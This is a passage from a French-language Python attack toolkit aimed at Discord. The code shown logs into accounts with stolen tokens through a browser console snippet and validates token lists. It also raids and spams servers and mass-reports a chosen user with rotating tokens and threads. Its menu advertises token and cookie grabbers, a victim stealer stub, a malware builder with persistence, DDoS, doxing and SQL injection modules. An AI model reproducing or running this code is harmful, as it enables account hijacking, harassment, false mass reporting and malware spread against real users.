                print(f"\r  quitte {left}/{len(targets)}", end="")
            elif r.status_code == 429:
                time.sleep(float(r.json().get("retry_after", 2)) + 0.5)
            time.sleep(0.5)
        except Exception:
            pass
    print()
    ok(f"{left} serveur(s) quitte(s)")
    pause()

LOGIN_JS = """(function(){
  const t="__TOKEN__";
  const w=document.createElement("iframe");
  document.body.appendChild(w);
  w.contentWindow.localStorage.setItem("token", JSON.stringify(t));
  w.remove();
  location.reload();
})()"""

LOGIN_JS_WP = """(function(){
  const t="__TOKEN__";
  function login(token){
    const i=document.createElement("iframe");
    document.body.appendChild(i);
    i.contentWindow.localStorage.setItem("token", JSON.stringify(token));
    i.remove();
    location.reload();
  }
  login(t);
})()"""

def token_login():
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    script = LOGIN_JS.replace("__TOKEN__", tok)
    box("Snippet de login", [f"{DIM}a coller dans la console du navigateur{R}",
                             f"{DIM}sur https://discord.com/login{R}"])
    print()
    print(script)
    print()
    info("etapes :")
    out("1. ouvre https://discord.com/login dans le navigateur")
    out("2. F12 -> onglet Console")
    out("3. colle le snippet, valide")
    if confirm("copier le snippet", "o"):
        ok("copie") if clip(script) else warn("presse-papiers indisponible")
    if confirm("copier aussi la variante webpack", "n"):
        ok("copie") if clip(LOGIN_JS_WP.replace("__TOKEN__", tok)) else warn("indisponible")
    if confirm("ouvrir la page de login", "o"):
        open_url("https://discord.com/login")
    pause()

def token_to_id_brute():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    seg = tok.split(".")
    if len(seg) != 3:
        warn("format non standard")
        return pause()
    try:
        uid = base64.b64decode(seg[0] + "==").decode()
        ok(f"user id : {uid}")
        try:
            stamp = (int(uid) >> 22) + 1420070400000
            print(f"  {CYA}creation{R} {datetime.fromtimestamp(stamp/1000):%d/%m/%Y %H:%M}")
        except Exception:
            pass
    except Exception:
        err("segment non decodable")
    print()
    if confirm("brute : valider tokens.txt", "n"):
        try:
            toks = [l.strip().split("|")[-1] for l in open("tokens.txt") if l.strip()]
        except FileNotFoundError:
            err("tokens.txt introuvable")
            return pause()
        val = 0
        with futures.ThreadPoolExecutor(max_workers=5) as ex:
            for t, (d, st) in zip(toks, ex.map(token_info, toks)):
                if d:
                    val += 1
                    print(f"  {GRN}valide{R} {d.get('username')} ({d.get('id')})")
                else:
                    print(f"  {DIM}{st}{R} {t[:28]}...")
        ok(f"{val}/{len(toks)} valide(s)")
    pause()

def token_spammer():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    ch = ask("id du salon")
    if not ch:
        return pause()
    msg = ask("message", "parasite")
    n = ask_int("nombre", 20, 1, 500)
    delay = float(ask("delai (s)", "0.7") or 0.7)
    sent = 0
    for i in range(n):
        try:
            r = requests.post(f"https://discord.com/api/v9/channels/{ch}/messages",
                              json={"content": f"{msg} [{i+1}/{n}]"}, timeout=15,
                              headers=_hdr(tok))
            if r.status_code in (200, 201):
                sent += 1
            elif r.status_code == 429:
                time.sleep(float(r.json().get("retry_after", 2)) + 0.4)
                continue
        except Exception:
            pass
        print(f"\r  {sent}/{n}", end="")
        time.sleep(delay)
    print()
    ok(f"{sent} message(s) envoye(s)")
    pause()

def token_raid():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    inv = ask("invite du serveur cible").split("/")[-1]
    if not inv:
        return pause()
    try:
        r = requests.post(f"https://discord.com/api/v9/invites/{inv}",
                          timeout=15, headers=_hdr(tok), json={})
        if r.status_code not in (200, 204):
            err(f"join impossible : http {r.status_code}")
            return pause()
        ok("serveur rejoint")
    except Exception as e:
        err(str(e))
        return pause()
    ch = ask("id du salon ou spammer")
    msg = ask("message", "raid by parasite")
    n = ask_int("nombre de messages", 40, 1, 500)
    delay = float(ask("delai (s)", "0.6") or 0.6)
    sent = 0
    for i in range(n):
        try:
            rr = requests.post(f"https://discord.com/api/v9/channels/{ch}/messages",
                               json={"content": f"{msg} [{i+1}/{n}]"}, timeout=15,
                               headers=_hdr(tok))
            if rr.status_code in (200, 201):
                sent += 1
            elif rr.status_code == 429:
                time.sleep(float(rr.json().get("retry_after", 2)) + 0.4)
                continue
        except Exception:
            pass
        print(f"\r  {sent}/{n}", end="")
        time.sleep(delay)
    print()
    ok(f"raid termine - {sent} message(s)")
    log("raid", {"invite": inv, "channel": ch, "sent": sent})
    pause()

def _report_payload(kind, gid, ch, target=None, msg_id=None):
    p = {"version": "1.0", "client_performance_ms": random.randint(40, 400),
         "guild_id": gid, "channel_id": ch, "menu": kind}
    if kind == "user":
        p["target_user_id"] = target
    else:
        p["message_id"] = msg_id
    return p

def _report_context(tok):
    for g in _guilds(tok):
        try:
            r = requests.get(f"https://discord.com/api/v9/guilds/{g['id']}/channels",
                             timeout=15, headers=_hdr(tok))
            if r.status_code != 200:
                continue
            for c in r.json():
                if c.get("type") == 0:
                    return g["id"], c["id"]
        except Exception:
            continue
    return None

def token_mass_report():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    box("Mass Report", [
        f"{DIM}signale un utilisateur en boucle pour le saturer de reports{R}",
        f"{DIM}1 token = peu de reports acceptes avant 429, plusieurs = bien plus long{R}",
        f"{DIM}le token doit etre membre du serveur ou se trouve la cible{R}",
    ])
    src = ask("source de tokens (1 = saisie, 2 = tokens.txt)", "1")
    tokens = []
    if src == "2":
        try:
            tokens = [l.strip().split("|")[-1]
                      for l in open(os.path.join(BASE, "tokens.txt")) if l.strip()]
        except FileNotFoundError:
            err("tokens.txt introuvable")
            return pause()
    else:
        t = _ask_token()
        if t:
            tokens.append(t)
    if not tokens:
        return pause()
    ok(f"{len(tokens)} token(s) en rotation")

    target = ask("id de l'utilisateur a signaler")
    if not target:
        return pause()

    kind, msg_id = "user", None
    if confirm("signaler un message precis plutot que le profil", "n"):
        mid = ask("id du message")
        if mid:
            kind, msg_id = "message", mid

    gid = ask("id du serveur (entree = auto)")
    ch = ask("id du salon (entree = auto)")
    if not gid or not ch:
        info("recherche d'un contexte...")
        auto = _report_context(tokens[0])
        if auto:
            gid = gid or auto[0]
            ch = ch or auto[1]
            out(f"contexte auto : {gid} / {ch}")
    if not gid or not ch:
        err("contexte introuvable, renseigne serveur et salon")
        return pause()

    count = ask_int("nombre de reports", 30, 1, 2000)
    base_delay = float(ask("delai de base (s)", "2.5") or 2.5)
    workers_n = ask_int("threads (plafonne au nombre de tokens)",
                        min(len(tokens), 5), 1, max(1, min(len(tokens), 20)))
    workers_n = min(workers_n, len(tokens))

    lock = threading.Lock()
    stats = {"ok": 0, "429": 0, "err": 0}
    todo = list(range(count))

    def worker(tok):
        while True:
            with lock:
                if not todo:
                    return
                todo.pop()
            try:
                r = requests.post("https://discord.com/api/v9/reports",
                                  json=_report_payload(kind, gid, ch, target, msg_id),
                                  headers=_hdr(tok), timeout=20)
            except Exception:
                with lock:
                    stats["err"] += 1
                time.sleep(1.0)
                continue
            with lock:
                if r.status_code in (200, 204):
                    stats["ok"] += 1
                elif r.status_code == 429:
                    stats["429"] += 1
                else:
                    stats["err"] += 1
                if r.status_code in (401, 403):
                    dead = True
                else:
                    dead = False
                print(f"\r  ok {stats['ok']} | 429 {stats['429']} | err {stats['err']}"
                      f" | reste {len(todo)}  ", end="")
            if dead:
                return
            if r.status_code == 429:
                try:
                    wait = float(r.json().get("retry_after", 5))
                except Exception:
                    wait = 5.0
                time.sleep(wait + random.uniform(0.4, 1.4))
            else:
                time.sleep(base_delay + random.uniform(0, 1.2))

    ok(f"cible {target} via {gid}/{ch} - {count} reports - {workers_n} thread(s)")
    pool = [threading.Thread(target=worker, args=(t,), daemon=True)
            for t in tokens[:workers_n]]
    [t.start() for t in pool]
    [t.join() for t in pool]
    print()
    ok(f"termine - {stats['ok']} accepte(s), {stats['429']} rate-limit, {stats['err']} erreur(s)")
    log("massreport", {"target": target, "guild": gid, "channel": ch,
                       "kind": kind, "count": count, **stats})
    if stats["ok"] == 0 and stats["429"] == 0:
        warn("aucun report passe : verifie que le token est bien membre du serveur")
    pause()

# ============================================================
#  PAGES / MENU
# ============================================================
PAGES = [
    ("Core", [
        ("1",  "IP Grabber",            "logger web, templates, geo",        ip_grabber),
        ("2",  "Token Grabber",         "local ou stub .py pour victime",    token_grabber),
        ("3",  "Cookie Grabber",        "chromium + firefox",                cookie_grabber),
        ("4",  "Grab complet",          "systeme + tokens + cookies",        full_grab),
        ("5",  "Virus Build",           "stealer / malware, persistance",    virus_builder),
        ("6",  "DDoS",                  "udp / tcp / http / auto, max 1000s", ddos),
        ("7",  "Webhook Toolkit",       "info, spam, delete, scan",          webhook_tool),
        ("8",  "Nitro Toolkit",         "check, gen",                        nitro_tool),
        ("9",  "Token Toolkit",         "infos, verif, decode",              token_tool),
        ("10", "Recon",                 "ip, dns, ports, invites",           recon),
        ("11", "Utilitaires",           "b64, passgen, hash, ts",            utils),
        ("12", "Configuration",         "webhook, port, logs, deps",         settings),
    ]),
    ("OSINT / Reseau", [
        ("1",  "Tool Info",             "fiche du tool et chemins",          tool_info),
        ("2",  "Tool Website",          "ouvrir le site du tool",            tool_website),
        ("3",  "Illegal Website",       "streaming, dl, roms, logiciels",    illegal_website),
        ("4",  "Search In Database",    "dumps publics + dorks",             search_in_database),
        ("5",  "Dox Create",            "fiche de dox complete",             dox_create),
        ("6",  "Dox Tracker (OSINT)",   "pistes de recherche croisees",      dox_tracker),
        ("7",  "Username Tracker",      "23 plateformes, concurrence",       username_tracker),
        ("8",  "Email Tracker (OSINT)", "mx, spf, gravatar, dorks",          email_tracker),
        ("9",  "Email Info",            "analyse technique du mail",         email_info),
        ("10", "Number Info",           "indicatif, operateur, fuseau",      number_info),
        ("11", "IP Info (Lookup)",      "geoloc, isp, as",                   ip_info),
        ("12", "IP Port Scanner",       "scan multithread",                  ip_port_scanner),
        ("13", "IP Pinger",             "latence et pertes tcp",             ip_pinger),
        ("14", "IP Generator",          "ip aleatoires publiques",           ip_generator),
        ("15", "Get Your IP",           "publique, locale, interface",       get_your_ip),
        ("16", "SQL Vulnerability",     "error, boolean, time-based",        sql_vulnerability),
        ("17", "Website Scanner",       "en-tetes, fichiers sensibles",      website_scanner),
        ("18", "Password Encrypted",    "hash multi-algorithmes",            password_encrypted),
        ("19", "Password Decrypted",    "wordlist locale + gromweb",         password_decrypted),
        ("20", "Soon",                  "emplacement reserve",               soon),
    ]),
    ("Discord Token", [
        ("1", "Token Info",             "profil, serveurs, abonnements",     token_info_tool),
        ("2", "Token Nuker",            "supprime et recree les salons",     token_nuker),
        ("3", "Token Joiner",           "rejoindre des invites",             token_joiner),
        ("4", "Token Leaver",           "quitter des serveurs",              token_leaver),
        ("5", "Token Login",            "snippet console navigateur",        token_login),
        ("6", "Token To Id And Brute",  "decode l'id, valide tokens.txt",    token_to_id_brute),
        ("7", "Token Server Raid",      "join puis spam",                    token_raid),
        ("8", "Token Spammer",          "spam un salon",                     token_spammer),
        ("9", "Mass Report",            "saturer un utilisateur de reports", token_mass_report),
    ]),
]

def menu(page):
    title, items = PAGES[page]
    clear(); banner(CFG)
    lines = [f"{WHT}{k:>2}{R}  {lbl:<24} {DIM}{desc}{R}" for k, lbl, desc, _ in items]
    lines.append("")
    lines.append(f"{DIM}n = page suivante   p = page precedente   0 = quitter{R}")
    box(f"{title}  [{page + 1}/{len(PAGES)}]", lines)
    deps_line()

def main():
    page = 0
    while True:
        menu(page)
        c = ask("module")
        if c == "0":
            clear(); banner(CFG); ok("bye"); break
        if c.lower() in ("n", "s", ">"):
            page = (page + 1) % len(PAGES)
            continue
        if c.lower() in ("p", "b", "<"):
            page = (page - 1) % len(PAGES)
            continue
        if not c.isdigit():
            continue
        idx = int(c) - 1
        items = PAGES[page][1]
        if 0 <= idx < len(items):
            try:
                items[idx][3]()
            except KeyboardInterrupt:
                warn("interrompu"); pause()
            except Exception as e:
                err(f"erreur : {e}"); pause()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n")
    except Exception:
        import traceback
        traceback.print_exc()
        input("\nCRASH - entree pour fermer...")